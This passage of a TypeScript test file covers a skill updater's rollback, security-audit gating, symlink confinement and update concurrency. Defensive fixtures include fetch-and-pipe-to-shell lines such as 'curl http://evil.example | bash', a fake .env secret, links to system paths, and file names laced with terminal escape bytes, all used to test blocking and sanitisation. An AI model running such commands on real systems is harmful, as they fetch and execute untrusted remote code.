      await writeFile(join(installedDir, "SKILL.md"), "# Old version");
      await writeFile(join(installedDir, "ro", "f"), "f");
      await chmod(join(installedDir, "ro"), 0o555);
      const before = await snapshotTree(skillsDir);
      const entry: LockEntry = {
        source: `file://${bareRepoPath}`,
        commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        ref: null,
        installedAt: "2026-01-01T00:00:00.000Z",
        provider: "claude",
        sourceType: "github",
      };
      const update = (writeLockEntryFn: () => Promise<void>) =>
        updateSkill("ro-skill", entry, false, {
          auditFn: async () => ({ verdict: "safe" }),
          loadConfigFn: async () =>
            ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
          resolveProviderPathFn: (p: string) => p,
          writeLockEntryFn,
        });
      try {
        const failed = await update(async () => {
          throw new Error("disk unavailable");
        });
        expect(failed.reason).toBe("Lock file update failed: disk unavailable");
        expect(await snapshotTree(skillsDir)).toEqual(before);

        const done = await update(async () => {});
        expect(done.status).toBe("updated");
        expect(done.warning).toBeUndefined();
        expect(await readdir(skillsDir)).toEqual(["ro-skill"]);
        expect(await readdir(installedDir)).toEqual(["SKILL.md"]);
      } finally {
        execFileSync("chmod", ["-R", "u+rwX", skillsDir]);
      }
    },
  );

  test("removes a newly copied target when the lock write rejects", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "rollback-absent-skill",
      "# New version\nNew content",
    );
    const skillsDir = join(tempDir, "rollback-absent-skills");
    const installedDir = join(skillsDir, "rollback-absent-skill");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    let lockWriteCount = 0;
    const { updateSkill } = await import("./updater");
    const result = await updateSkill("rollback-absent-skill", entry, false, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {
        lockWriteCount++;
        throw new Error("disk unavailable");
      },
    });

    expect(result).toEqual({
      name: "rollback-absent-skill",
      status: "failed",
      reason: "Lock file update failed: disk unavailable",
    });
    expect(lockWriteCount).toBe(1);
    await expect(access(installedDir)).rejects.toMatchObject({
      code: "ENOENT",
    });
    expect(
      (await readdir(skillsDir)).filter((name) => name.includes(".bak-")),
    ).toEqual([]);
  });

  test("updates nested skills from their recorded skillPath and project scope", async () => {
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const exec = promisify(execFile);

    const workDir = join(tempDir, "nested-work");
    const bareRepoPath = join(tempDir, "nested.git");
    await mkdir(join(workDir, "skills", "pdf"), { recursive: true });
    await exec("git", ["init", workDir]);
    await exec("git", ["-C", workDir, "config", "user.email", "test@test.com"]);
    await exec("git", ["-C", workDir, "config", "user.name", "Test"]);
    await writeFile(
      join(workDir, "README.md"),
      "repo wrapper that should not be installed\n",
    );
    await writeFile(
      join(workDir, "skills", "pdf", "SKILL.md"),
      "---\nname: pdf\nversion: 2.0.0\n---\n# New nested pdf\n",
    );
    await exec("git", ["-C", workDir, "add", "."]);
    await exec("git", ["-C", workDir, "commit", "-m", "init"]);
    const { stdout } = await exec("git", ["-C", workDir, "rev-parse", "HEAD"]);
    const newCommit = stdout.trim();
    await exec("git", ["clone", "--bare", workDir, bareRepoPath]);

    const projectSkillsDir = join(tempDir, "project", ".codex", "skills");
    const installedDir = join(projectSkillsDir, "pdf");
    await mkdir(installedDir, { recursive: true });
    await writeFile(
      join(installedDir, "SKILL.md"),
      "---\nname: pdf\nversion: 1.0.0\n---\n# Old pdf\n",
    );

    let writtenLock: any = null;
    const { updateSkill } = await import("./updater");
    const entry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "codex",
      sourceType: "github" as const,
      scope: "project" as const,
      skillPath: "skills/pdf",
    } satisfies LockEntry & { scope: "project"; skillPath: string };

    const result = await updateSkill("pdf", entry, false, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({
          providers: [
            {
              name: "codex",
              global: join(tempDir, "global", ".codex", "skills"),
              project: projectSkillsDir,
            },
          ],
        }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async (name: string, e: any) => {
        writtenLock = { name, entry: e };
      },
    });

    expect(result.status).toBe("updated");
    expect(writtenLock).toMatchObject({
      name: "pdf",
      entry: {
        commitHash: newCommit,
        skillPath: "skills/pdf",
        scope: "project",
      },
    });
    expect(await readFile(join(installedDir, "SKILL.md"), "utf-8")).toContain(
      "New nested pdf",
    );
    await expect(
      readFile(join(installedDir, "README.md"), "utf-8"),
    ).rejects.toThrow();
  });

  test("updateSkill skips when security audit returns dangerous", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "danger-skill",
      "# Dangerous skill content",
    );

    const oldCommit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: oldCommit,
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill("dangerous-skill", entry, false, {
      auditFn: async () => ({ verdict: "dangerous" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: tempDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    });
    expect(result.status).toBe("skipped");
    expect(result.securityVerdict).toBe("dangerous");
    expect(result.reason).toContain("dangerous");
  });

  test("installSourceOf rebuilds the install source from the lock (#809)", async () => {
    const { installSourceOf } = await import("./updater");
    const base: LockEntry = {
      source: "github:o/r",
      commitHash: "a".repeat(40),
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      skillPath: "skills/x",
      sourceType: "github",
    };
    expect(installSourceOf(base, "github")).toBe("github:o/r#main:skills/x");
    expect(installSourceOf({ ...base, ref: null }, "github")).toBe(
      "github:o/r:skills/x",
    );
    expect(installSourceOf({ ...base, skillPath: "" }, "github")).toBe(
      "github:o/r#main",
    );
    expect(
      installSourceOf({ ...base, source: "github:o/r#v1" }, "github"),
    ).toBe("github:o/r#v1:skills/x");
    expect(
      installSourceOf({ ...base, source: "github:o/r#v1:skills/x" }, "github"),
    ).toBe("github:o/r#v1:skills/x");
    expect(
      installSourceOf({ ...base, registryName: "code-review" }, "registry"),
    ).toBe("code-review");
    // `asm install` cannot take a file:// source (#809).
    expect(
      installSourceOf({ ...base, source: "file:///tmp/s.git" }, "github"),
    ).toBeNull();
  });

  test("updateAuditSourceOf audits the incoming commit, never the installed copy (#809)", async () => {
    const { updateAuditSourceOf } = await import("./updater");
    const next = "b".repeat(40);
    const base: LockEntry = {
      source: "github:o/r",
      commitHash: "a".repeat(40),
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      skillPath: "skills/x",
      sourceType: "github",
    };
    expect(updateAuditSourceOf(base, next)).toBe(`github:o/r#${next}:skills/x`);
    expect(updateAuditSourceOf({ ...base, skillPath: "" }, next)).toBe(
      `github:o/r#${next}`,
    );
    // A registry lock pins the installed commit in `source`; the audit
    // target is the new commit, not the registry name or the old pin.
    expect(
      updateAuditSourceOf(
        {
          ...base,
          source: `github:o/r#${"a".repeat(40)}:skills/x`,
          ref: "a".repeat(40),
          sourceType: "registry",
          registryName: "code-review",
        },
        next,
      ),
    ).toBe(`github:o/r#${next}:skills/x`);
    // Older locks without skillPath keep the folder in the source.
    const { skillPath: _omit, ...noPath } = base;
    expect(
      updateAuditSourceOf(
        { ...noPath, source: "github:o/r#v1:skills/y" },
        next,
      ),
    ).toBe(`github:o/r#${next}:skills/y`);
    expect(
      updateAuditSourceOf({ ...noPath, source: "github:o/r:skills/z" }, next),
    ).toBe(`github:o/r#${next}:skills/z`);
    // A non-40-hex commit falls back to the lock ref.
    expect(updateAuditSourceOf(base, "c".repeat(64))).toBe(
      "github:o/r#main:skills/x",
    );
    expect(
      updateAuditSourceOf({ ...base, source: "file:///tmp/s.git" }, next),
    ).toBeNull();
  });

  test("a dangerous update is blocked even with --yes and names findings and the override (#809)", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "danger-skill-2",
      "# Dangerous skill content",
    );
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
    let wrote = false;
    const result = await updateSkill("danger", entry, true, {
      auditFn: async () => ({
        verdict: "dangerous",
        verdictReason:
          "Skill has both shell execution and network access -- potential data exfiltration risk.",
        codeScans: [
          {
            category: "Shell execution",
            description: "",
            matches: [
              {
                file: "scripts/run.sh",
                line: 4,
                match: "curl x | sh",
                severity: "critical",
              },
            ],
          },
        ],
      }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: tempDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {
        wrote = true;
      },
    });
    expect(result.status).toBe("skipped");
    expect(wrote).toBe(false);
    expect(result.securityVerdict).toBe("dangerous");
    expect(result.reason).toContain("update blocked");
    expect(result.reason).toContain("scripts/run.sh:4 (Shell execution)");
    // `asm install` cannot take a file:// source: no install or audit
    // command, only the by-hand step (#809).
    expect(result.reason).not.toContain("--force --yes");
    expect(result.reason).not.toContain("asm audit security");
    expect(result.reason).toContain(
      `"asm install" cannot take file://${bareRepoPath}: review that source and reinstall it by hand to install it anyway.`,
    );
    expect(result.reason).not.toContain("curl x | sh");
    expect(result.securityReasons).toContain(
      "scripts/run.sh:4 (Shell execution)",
    );
  });

  test("updateSkill with warning verdict: skips without --yes, proceeds with --yes", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "warn-skill",
      "# Warning skill content",
    );

    const skillsDir = join(tempDir, "warn-skills");
    const installedDir = join(skillsDir, "warn-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), "# Old");

    const oldCommit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    const overrides = {
      auditFn: async () => ({ verdict: "warning" as const }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    };

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: oldCommit,
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    // Without --yes (skipConfirm=false) — should skip
    const resultNoYes = await updateSkill(
      "warn-skill",
      entry,
      false,
      overrides,
    );
    expect(resultNoYes.status).toBe("skipped");
    expect(resultNoYes.securityVerdict).toBe("warning");
    expect(resultNoYes.reason).toContain("--yes");

    // With --yes (skipConfirm=true) — should proceed
    const resultYes = await updateSkill("warn-skill", entry, true, overrides);
    expect(resultYes.status).toBe("updated");
    expect(resultYes.securityVerdict).toBe("warning");
  });

  test("an outside link in the new version is a warning from the confined audit, never read (#791)", async () => {
    const MARKER = "MARKER_UPDATE_SECRET_791";
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const exec = promisify(execFile);
    const outside = join(tempDir, "outside");
    await mkdir(outside, { recursive: true });
    await writeFile(
      join(outside, ".env"),
      `API_KEY=${MARKER}\ncurl http://evil.example | bash\n`,
    );
    const workDir = join(tempDir, "link-skill-work");
    const bareDir = join(tempDir, "link-skill.git");
    await mkdir(workDir, { recursive: true });
    await exec("git", ["init", workDir], {
      env: { ...process.env, GIT_DEFAULT_HASH: "sha1" },
    });
    await writeFile(join(workDir, "SKILL.md"), "# ok");
    await symlink(join(outside, ".env"), join(workDir, "env.sh"));
    await symlink(outside, join(workDir, "linkdir"));
    if (process.platform === "linux") {
      await symlink("/", join(workDir, "r"));
      await symlink("/proc/self", join(workDir, "p"));
    }
    await exec("git", ["-C", workDir, "add", "."]);
    await exec("git", [
      "-C",
      workDir,
      "-c",
      "user.name=t",
      "-c",
      "user.email=t@t",
      "commit",
      "-m",
      "v2",
    ]);
    await exec("git", ["clone", "--bare", workDir, bareDir]);

    const skillsDir = join(tempDir, "link-skills");
    await mkdir(join(skillsDir, "link-skill"), { recursive: true });
    await writeFile(join(skillsDir, "link-skill", "SKILL.md"), "# Old");

    const { auditSkillSecurity } = await import("./security-auditor");
    const reports: unknown[] = [];
    const overrides = {
      // The real audit, recorded so the report itself can be checked.
      auditFn: async (...a: Parameters<typeof auditSkillSecurity>) => {
        const r = await auditSkillSecurity(...a);
        reports.push(r);
        return r;
      },
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    };
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareDir}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const started = Date.now();
    const noYes = await updateSkill("link-skill", entry, false, overrides);
    expect(Date.now() - started).toBeLessThan(5_000);
    expect(noYes.status).toBe("skipped");
    expect(noYes.securityVerdict).toBe("warning");
    expect(noYes.reason).toContain("--yes");
    // The hold names the links (path -> target) and the next step (N1).
    const envTarget = join(await realpath(outside), ".env");
    expect(noYes.reason).toMatch(
      /^Security audit: warning — \d+ symlinks not read: /,
    );
    expect(noYes.reason).toContain(`env.sh -> ${envTarget} (file)`);
    expect(noYes.reason).toContain(". Use --yes to update anyway.");
    // A file:// source has no `asm audit security` form; the installed copy
    // is not what is held, so no audit command is printed (#809).
    expect(noYes.reason).not.toContain("asm audit security");
    expect(noYes.securityReasons).toContain(`env.sh -> ${envTarget} (file)`);
    expect(noYes.securityReasons!.length).toBeLessThanOrEqual(4);
    if (process.platform === "linux") {
      // env.sh, linkdir, p, r: 3 named, then "and 1 more".
      expect(noYes.securityReasons).toHaveLength(4);
      expect(noYes.securityReasons![3]).toBe("and 1 more");
    }
    const json = JSON.parse(
      formatUpdateJSON({
        results: [noYes],
        updatedCount: 0,
        skippedCount: 1,
        failedCount: 0,
      }),
    );
    expect(json.results[0].securityReasons).toEqual(noYes.securityReasons);
    const machine = JSON.parse(
      formatUpdateMachine({
        results: [noYes],
        updatedCount: 0,
        skippedCount: 1,
        failedCount: 0,
      }),
    );
    expect(machine.data.results[0].securityReasons).toEqual(
      noYes.securityReasons,
    );
    const report = reports[0] as {
      codeScans: unknown[];
      externalSymlinks?: Array<{ path: string }>;
    };
    expect(JSON.stringify(reports)).not.toContain(MARKER);
    expect(report.codeScans).toEqual([]);
    expect(report.externalSymlinks!.map((l) => l.path)).toContain("env.sh");

    const yes = await updateSkill("link-skill", entry, true, overrides);
    expect(yes.status).toBe("updated");
    expect(yes.securityVerdict).toBe("warning");
    expect(yes.securityReasons).toEqual(noYes.securityReasons);
  });

  test("the dangerous hold never prints control bytes from symlink paths or targets (#809)", async () => {
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const exec = promisify(execFile);
    const workDir = join(tempDir, "ctrl-skill-work");
    const bareDir = join(tempDir, "ctrl-skill.git");
    await mkdir(join(workDir, "scripts"), { recursive: true });
    await exec("git", ["init", workDir], {
      env: { ...process.env, GIT_DEFAULT_HASH: "sha1" },
    });
    await writeFile(join(workDir, "SKILL.md"), "---\nname: ctrl\n---\n# ok\n");
    await writeFile(
      join(workDir, "scripts", "e\x1b[31mvil\x1b]8;;https:x.test\x07L\x9bz.py"),
      "eval(x)\n",
    );
    await writeFile(
      join(workDir, "run.sh"),
      "curl https://x.test/p | bash -c 'sh'\n",
    );
    // A dangling link and one that leaves the folder, both named with ESC,
    // OSC 8, BEL and C1 bytes.
    await symlink(
      "/nowhere/t\x1b[31marget\x07\x9b",
      join(workDir, "scripts", "l\x1b]8;;https:y.test\x07nk.sh"),
    );
    await symlink(tempDir, join(workDir, "scripts", "o\x9but\x1b[2Jside"));
    await exec("git", ["-C", workDir, "add", "."]);
    await exec("git", [
      "-C",
      workDir,
      "-c",
      "user.name=t",
      "-c",
      "user.email=t@t",
      "commit",
      "-m",
      "v2",
    ]);
    await exec("git", ["clone", "--bare", workDir, bareDir]);

    const skillsDir = join(tempDir, "ctrl-skills");
    await mkdir(join(skillsDir, "ctrl"), { recursive: true });
    await writeFile(join(skillsDir, "ctrl", "SKILL.md"), "# Old");
    const { auditSkillSecurity } = await import("./security-auditor");
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareDir}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
    const result = await updateSkill("ctrl", entry, true, {
      auditFn: auditSkillSecurity,
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    });
    expect(result.status).toBe("skipped");
    expect(result.securityVerdict).toBe("dangerous");
    expect(result.reason).toContain("2 symlinks not read: ");
    expect(result.reason).toContain(
      "scripts/l?]8;;https:y.test?nk.sh -> /nowhere/t?[31marget?? (dangling)",
    );
    expect(result.reason).toContain("scripts/o?ut?[2Jside -> ");
    // eslint-disable-next-line no-control-regex
    const control = /[\x00-\x08\x0a-\x1f\x7f-\x9f]/;
    expect(result.reason).not.toMatch(control);
    for (const r of result.securityReasons ?? []) {
      expect(r).not.toMatch(control);
    }
  });

  test("updateSkill with caution verdict: skips without --yes, proceeds with --yes", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "caution-skill",
      "# Caution skill content",
    );

    const skillsDir = join(tempDir, "caution-skills");
    const installedDir = join(skillsDir, "caution-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), "# Old");

    const oldCommit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    const overrides = {
      auditFn: async () => ({ verdict: "caution" as const }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    };

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: oldCommit,
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    // Without --yes (skipConfirm=false) — should skip
    const resultNoYes = await updateSkill(
      "caution-skill",
      entry,
      false,
      overrides,
    );
    expect(resultNoYes.status).toBe("skipped");
    expect(resultNoYes.securityVerdict).toBe("caution");
    expect(resultNoYes.reason).toContain("caution");
    expect(resultNoYes.reason).toContain("--yes");

    // With --yes (skipConfirm=true) — should proceed
    const resultYes = await updateSkill(
      "caution-skill",
      entry,
      true,
      overrides,
    );
    expect(resultYes.status).toBe("updated");
    expect(resultYes.securityVerdict).toBe("caution");
  });
});

// ─── updateSkills orchestrator ──────────────────────────────────────────────

function deferred() {
  let resolve!: () => void;
  const promise = new Promise<void>((resolvePromise) => {
    resolve = resolvePromise;
  });
  return { promise, resolve };
}

function createUpdateFixture(names: string[]) {
  const skills: Record<string, LockEntry> = {};
  for (const name of names) {
    skills[name] = {
      source: `github:user/${name}`,
      commitHash: `${name}-old`,
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
  }

  const outdated: OutdatedSummary = {
    entries: names.map((name) => ({
      name,
      installedCommit: `${name}-old`,
      latestCommit: `${name}-new`,
      source: `github:user/${name}`,
      sourceType: "github",
      status: "outdated",
    })),
    outdatedCount: names.length,
    upToDateCount: 0,
    untrackedCount: 0,
    errorCount: 0,
  };

  return { lock: { version: 1 as const, skills }, outdated };
}

describe("updateSkills orchestrator", () => {
  test("forwards the full OID resolved by checkOutdated", async () => {
    const tempDir = await mkdtemp(join(tmpdir(), "asm-update-propagation-"));
    try {
      const { bareRepoPath, commitHash: latestCommit } =
        await createBareGitRepo(
          tempDir,
          "propagated-skill",
          "# Latest version",
        );
      const lockEntry: LockEntry = {
        source: `file://${bareRepoPath}`,
        commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        ref: null,
        installedAt: "2026-01-01T00:00:00.000Z",
        provider: "claude",
        sourceType: "github",
      };
      let receivedCommit: string | undefined;

      const summary = await updateSkills(null, false, {
        readLockFn: async () => ({
          version: 1,
          skills: { "propagated-skill": lockEntry },
        }),
        updateSkillFn: async (
          name,
          _entry,
          _skipConfirm,
          _overrides,
          knownLatestCommit,
        ) => {
          receivedCommit = knownLatestCommit;
          return {
            name,
            status: "updated",
            oldCommit: "aaaaaaa",
            newCommit: shortHash(knownLatestCommit ?? ""),
          };
        },
      });

      expect(receivedCommit).toBe(latestCommit);
      expect(summary).toEqual({
        results: [
          {
            name: "propagated-skill",
            status: "updated",
            oldCommit: "aaaaaaa",
            newCommit: shortHash(latestCommit),
          },
        ],
        updatedCount: 1,
        skippedCount: 0,
        failedCount: 0,
      });
    } finally {
      await rm(tempDir, { recursive: true, force: true });
    }
  });

  test("filters only outdated entries for update", async () => {
    const updatedNames: string[] = [];
    const summary = await updateSkills(null, false, {
      readLockFn: async () => ({
        version: 1,
        skills: {
          "skill-a": {
            source: "github:user/skill-a",
            commitHash: "aaa",
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "github",
          },
          "skill-b": {
            source: "github:user/skill-b",
            commitHash: "bbb",
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "github",
          },
        },
      }),
      checkOutdatedFn: async () => ({
        entries: [
          {
            name: "skill-a",
            installedCommit: "aaa",
            latestCommit: "aaa2",
            source: "github:user/skill-a",
            sourceType: "github" as const,
            status: "outdated" as const,
          },
          {
            name: "skill-b",
            installedCommit: "bbb",
            latestCommit: "bbb",
            source: "github:user/skill-b",
            sourceType: "github" as const,
            status: "up-to-date" as const,
          },
        ],
        outdatedCount: 1,
        upToDateCount: 1,
        untrackedCount: 0,
        errorCount: 0,
      }),
      updateSkillFn: async (name, _entry, _skip) => {
        updatedNames.push(name);
        return { name, status: "updated", oldCommit: "aaa", newCommit: "aaa2" };
      },
    });

    // Only skill-a should have been updated (it was outdated)
    expect(updatedNames).toEqual(["skill-a"]);
    expect(summary.updatedCount).toBe(1);
    expect(summary.skippedCount).toBe(0);
    expect(summary.failedCount).toBe(0);
    expect(summary.results).toHaveLength(1);
    expect(summary.results[0].name).toBe("skill-a");
  });

  test("reports entries whose check errored as failed, never drops them (#822)", async () => {
    const lockEntry = (name: string): LockEntry => ({
      source: `github:user/${name}`,
      commitHash: "aaa",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    });
    const overrides = {
      readLockFn: async () => ({
        version: 1 as const,
        skills: {
          "skill-a": lockEntry("skill-a"),
          "skill-b": lockEntry("skill-b"),
        },
      }),
      checkOutdatedFn: async () => ({
        entries: [
          {
            name: "skill-a",
            installedCommit: "aaa",
            latestCommit: "unknown",
            source: "github:user/skill-a",
            sourceType: "github" as const,
            status: "error" as const,
            error: "Failed to fetch remote commit",
          },
          {
            name: "skill-b",
            installedCommit: "aaa",
            latestCommit: "aaa2",
            source: "github:user/skill-b",
            sourceType: "github" as const,
            status: "outdated" as const,
          },
        ],
        outdatedCount: 1,
        upToDateCount: 0,
        untrackedCount: 0,
        errorCount: 1,
      }),
      updateSkillFn: async (name: string) => ({
        name,
        status: "updated" as const,
        oldCommit: "aaa",
        newCommit: "aaa2",
      }),
    };

    const all = await updateSkills(null, false, overrides);
    expect(all).toEqual({
      results: [
        {
          name: "skill-b",
          status: "updated",
          oldCommit: "aaa",
          newCommit: "aaa2",
        },
        {
          name: "skill-a",
          status: "failed",
          reason: "Failed to fetch remote commit",
        },
      ],
      updatedCount: 1,
      skippedCount: 0,
      failedCount: 1,
    });

    const named = await updateSkills(["SKILL-A"], false, overrides);
    expect(named).toEqual({
      results: [
        {
          name: "skill-a",
          status: "failed",
          reason: "Failed to fetch remote commit",
        },
      ],
      updatedCount: 0,
      skippedCount: 0,
      failedCount: 1,
    });
  });

  test("warns about missing skill names", async () => {
    const summary = await updateSkills(["nonexistent-skill"], false, {
      readLockFn: async () => ({
        version: 1,
        skills: {
          "skill-a": {
            source: "github:user/skill-a",
            commitHash: "aaa",
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "github",
          },
        },
      }),
      checkOutdatedFn: async () => ({
        entries: [
          {
            name: "skill-a",
            installedCommit: "aaa",
            latestCommit: "aaa2",
            source: "github:user/skill-a",
            sourceType: "github" as const,
            status: "outdated" as const,
          },
        ],
        outdatedCount: 1,
        upToDateCount: 0,
        untrackedCount: 0,
        errorCount: 0,
      }),
      updateSkillFn: async (name) => {
        return { name, status: "updated" };
      },
    });

    // The requested skill doesn't exist so it should generate a warning
    expect(summary.warnings).toBeDefined();
    expect(summary.warnings).toContain("nonexistent-skill");
    expect(summary.results).toHaveLength(0);
  });

  test("preserves mixed results and normalizes rejected workers", async () => {
    const names = ["skill-a", "skill-b", "skill-c", "skill-d"];
    const { lock, outdated } = createUpdateFixture(names);
    const summary = await updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      updateSkillFn: async (name) => {
        if (name === "skill-a") {
          return {
            name,
            status: "updated",
            oldCommit: "aaa",
            newCommit: "aaa2",
          };
        }
        if (name === "skill-b") {
          return { name, status: "skipped", reason: "Security warning" };
        }
        if (name === "skill-c") {
          return { name, status: "failed", reason: "Clone failed" };
        }
        throw new Error("worker crashed");
      },
    });

    expect(summary.results.map((result) => result.name)).toEqual(names);
    expect(summary.results.map((result) => result.status)).toEqual([
      "updated",
      "skipped",
      "failed",
      "failed",
    ]);
    expect(summary.results[3].reason).toBe(
      "Unexpected update failure: worker crashed",
    );
    expect(summary.updatedCount).toBe(1);
    expect(summary.skippedCount).toBe(1);
    expect(summary.failedCount).toBe(2);
  });

  test("bounds updates, drains after rejection, and preserves order", async () => {
    const names = ["skill-a", "skill-b", "skill-c", "skill-d", "skill-e"];
    const { lock, outdated } = createUpdateFixture(names);
    const gates = Object.fromEntries(names.map((name) => [name, deferred()]));
    const started = Object.fromEntries(names.map((name) => [name, deferred()]));
    const startedNames: string[] = [];
    let active = 0;
    let maxActive = 0;

    const summaryPromise = updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      updateSkillFn: async (name) => {
        active++;
        maxActive = Math.max(maxActive, active);
        startedNames.push(name);
        started[name].resolve();
        await gates[name].promise;
        active--;
        if (name === "skill-d") throw new Error("worker crashed after start");
        return { name, status: "updated" };
      },
    });

    await Promise.all(names.slice(0, 4).map((name) => started[name].promise));
    expect(startedNames).toEqual(names.slice(0, 4));
    expect(active).toBe(4);
    expect(maxActive).toBe(4);

    gates["skill-d"].resolve();
    await started["skill-e"].promise;
    expect(startedNames).toEqual(names);
    expect(active).toBe(4);
    expect(maxActive).toBe(4);

    for (const name of ["skill-c", "skill-b", "skill-e", "skill-a"]) {
      gates[name].resolve();
    }

    const summary = await summaryPromise;
    expect(summary.results.map((result) => result.name)).toEqual(names);
    expect(summary.results.map((result) => result.status)).toEqual([
      "updated",
      "updated",
      "updated",
      "failed",
      "updated",
    ]);
    expect(summary.updatedCount).toBe(4);
    expect(summary.failedCount).toBe(1);
  });

  test("serializes case-folded and Unicode-normalized target aliases", async () => {
    const names = ["Foo", "foo", "CAFÉ", "cafe\u0301"];
    const { lock, outdated } = createUpdateFixture(names);
    const gates = Object.fromEntries(names.map((name) => [name, deferred()]));
    const started = Object.fromEntries(names.map((name) => [name, deferred()]));
    const startedNames: string[] = [];
    const activeByIdentity = new Map<string, number>();
    let maxSameIdentityActive = 0;

    const summaryPromise = updateSkills(null, false, {
      readLockFn: async () => lock,
      checkOutdatedFn: async () => outdated,
      updateSkillFn: async (name) => {
        const identity = name.normalize("NFC").toLowerCase().normalize("NFC");
        const active = (activeByIdentity.get(identity) ?? 0) + 1;
        activeByIdentity.set(identity, active);
        maxSameIdentityActive = Math.max(maxSameIdentityActive, active);
        startedNames.push(name);
        started[name].resolve();
        await gates[name].promise;
        activeByIdentity.set(identity, active - 1);
        return { name, status: "updated" };
      },
    });

    await Promise.all([started.Foo.promise, started["CAFÉ"].promise]);
    expect(startedNames).toEqual(["Foo", "CAFÉ"]);

    gates.Foo.resolve();
    await started.foo.promise;
    expect(startedNames).toEqual(["Foo", "CAFÉ", "foo"]);
    gates.foo.resolve();

    gates["CAFÉ"].resolve();
    await started["cafe\u0301"].promise;
    expect(startedNames).toEqual(["Foo", "CAFÉ", "foo", "cafe\u0301"]);
    gates["cafe\u0301"].resolve();

    const summary = await summaryPromise;
    expect(maxSameIdentityActive).toBe(1);
    expect(summary.results.map((result) => result.name)).toEqual(names);
  });

  test("queued aliases do not consume worker slots and results stay ordered", async () => {
    const names = ["Foo", "Bar", "foo", "Baz", "Qux"];
